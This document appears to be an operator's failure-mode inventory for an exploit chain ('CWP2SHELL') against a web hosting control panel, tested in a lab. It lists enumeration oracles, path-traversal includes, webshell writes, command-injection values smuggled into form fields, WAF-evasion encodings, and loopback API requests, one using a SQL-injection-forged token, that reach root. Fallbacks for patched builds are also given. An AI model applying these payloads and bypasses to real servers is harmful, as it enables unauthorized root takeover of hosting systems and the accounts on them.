# CWP2SHELL — Failure-Mode Inventory

Verify each row in the lab before trusting the stage. "Observed" = reproduced here.
Variant columns: V18 = cwp2shell-lab:1.8 (unhardened), HARD = CWSIM_HARDENED=1 + API_HARDENED=1.

| # | Stage | Failure mode | Detection signal | Fallback | Lab status |
|---|---|---|---|---|---|
| 1 | Account oracle | target is not CWP (no `/<account>/` routing) | `GET /x/` returns a generic 404 body for every name; server header lacks `cwpsrv`/`apache`+2083 pattern | skip 2083, try admin 2031/2087 fingerprint, abort cleanly | observed: `/nope123/` -> 404 vs `/labtest/` -> 200 |
| 2 | Account oracle | account name unknown | 404 for every candidate | candidate list (wordlist, CT logs, domain name, `/home/<user>` leak) | observed: oracle distinguishes |
| 3 | Pre-auth dispatch | target patched >= 1.12 (exit() + session gate) | unauth request returns 302 with **empty body** and no module output | authenticated mode `--user/--pass`: fire modules with a cookie | observed: HARD -> 302 len=0 |
| 4 | Pre-auth dispatch | build 1.12–1.16 (pre-auth closed, modules patched) | unauth 302 empty **and** authenticated module calls also fail | use a *legit* account's own session (still reaches user API) | assumption (needs a real 1.12–1.16 build) |
| 5 | Module include | module name filtered by a WAF on `..` | 403/406 on traversal request; plain module requests still 200 | encoding ladder: `%2e%2e/`, `..%2f`, `....//`, double-encode, case, `%252e` | assumption (no WAF variant built) |
| 6 | phpini_editor write | `file` path rejected by `open_basedir` | `written=0` in body | write into `/tmp` or the account's own `public_html` | observed: write to web path worked as www-data |
| 7 | phpini_editor write | `addslashes()` kills quote-bearing webshell | webshell 500s / parse error when executed | split payload across `title`/`value` with `//` to swallow `=` (documented technique) | observed: 302 + `94011` returned through traversal include |
| 8 | phpini_editor cmd | `addlabelphpiniadv` sink removed (>=1.16) | body not `rm executed`, command never runs | use `protected_directory` sink, else `acc=update` write + traversal include | observed: both sinks fire on V18 |
| 9 | phpini_editor cmd | command runs but loops `curl` to 2302 with no timeout -> request hangs | HTTP client timeout, no marker file | pass `-m`/`--max-time` to every sub-command; verify marker, not response | observed: `-i -X POST` without `-m` hung the browser request (lesson) |
| 10 | protected_directory | target dir not writable by account (`sed` temp file) | `sed: couldn't open temporary file ... Permission denied` in body | aim at a dir the account owns (`public_html`), or use the phpini sink | observed: exactly this error on a root-owned dir |
| 11 | Loopback API | 2302 unreachable from the foothold (no curl/wget, PHP `disable_functions=shell_exec`) | relay command errors, no marker file | use the in-band webshell (`?c=`) to run the relay; PHP `file_get_contents("http://127.0.0.1:2302/...")` | observed: shell relay worked; marker `uid=0` |
| 12 | Loopback API | route gated (>=1.29) | `{"error":"Token Invalid"}` | other ungated route (77877 list); SQLi-forged token (77879 -> 77880) | observed: HARD -> Token Invalid, no marker |
| 13 | Loopback API | `restoredatabase` scoped to account (>=1.27) | route 403 before handler | `/valid_token/` shell (104080) or `/newpass/` (77880) | assumption |
| 14 | Root edge | both root edges fixed (>=1.29) but JSON still returned | no marker file, no `uid=0` | 77881 blind DB read as MySQL root (disclosure instead of shell) | assumption |
| 15 | Any | command output eaten by WAF/response filter | request 200 but no output | blind mode: write marker to a path the attacker reads later | observed: marker-file pattern used throughout |
| 16 | Account enumeration | 302-on-exists oracle changes (patched 1.12 changes the response shape) | every name returns 302 | switch to authenticated mode with given credentials | assumption |
| 17 | Traversal read-back | `include_once`/opcache caches the resolved path, so a second read of the same file in the same worker returns nothing (`302`, len=0) | marker read empty on retry, non-empty on first attempt | stage every read to a **unique** filename (`.cwp2s_rd_<rand>.php`) and never reuse a read path | observed: repeated identical read -> len=0, fresh path -> 54b |
| 18 | Traversal include | including a file whose name ends in `.php` appends `.php` again (`...14801.php` -> `.php.php`) | read empty when the path already carries the extension | pass the module path **without** the `.php` suffix | observed: `...14801` works, `...14801.php` empty |
| 19 | Any relay | a relayed `curl` with no `--max-time` makes the PHP worker block until PHP `max_execution_time`, hanging the caller | request never returns (client timeout) | always pass `-m`/`--max-time` to relayed HTTP calls | observed: an early manual probe hung ~300s |

## Observed states (evidence, not assumption)
- `POST /labtest/index.php?module=phpini_editor&acc=update` -> `written=NN to=<path>` -> webshell readable and executing.
- `POST /labtest/index.php?module=phpini_editor&acc=addlabelphpiniadv` with `hfilename=x ; id > /tmp/.cwsim_uid ; chmod 666 ... ; echo` -> `/tmp/.cwsim_uid` = `uid=33(www-data)`.
- `POST /labtest/index.php?module=protected_directory&acc=deletedp` with `file=/tmp/x ; whoami > /tmp/.cwsim_who ; #` -> `/tmp/.cwsim_who` = `www-data`.
- `GET /labtest/index.php?module=../../../../../../../../../../var/www/html/cwsim/public/m2` -> `302` + `999` (in-band RCE through the traversal include).
- `POST 127.0.0.1:2302/v1/restoredatabase/` `file=/dev/null ; id > ... ; echo` -> marker = `uid=0(root)`.
- `POST 127.0.0.1:2302/v1/valid_token/` `user=x' ; id > ... ; echo '` -> marker = `uid=0(root)`.
- `POST 127.0.0.1:2302/v1/newpass/` UNION-forged `access_token` -> marker = `uid=0(root)`.
- Hardened variant: all four of the above fail; API returns `{"error":"Token Invalid"}`; traversal returns 302/len=0.
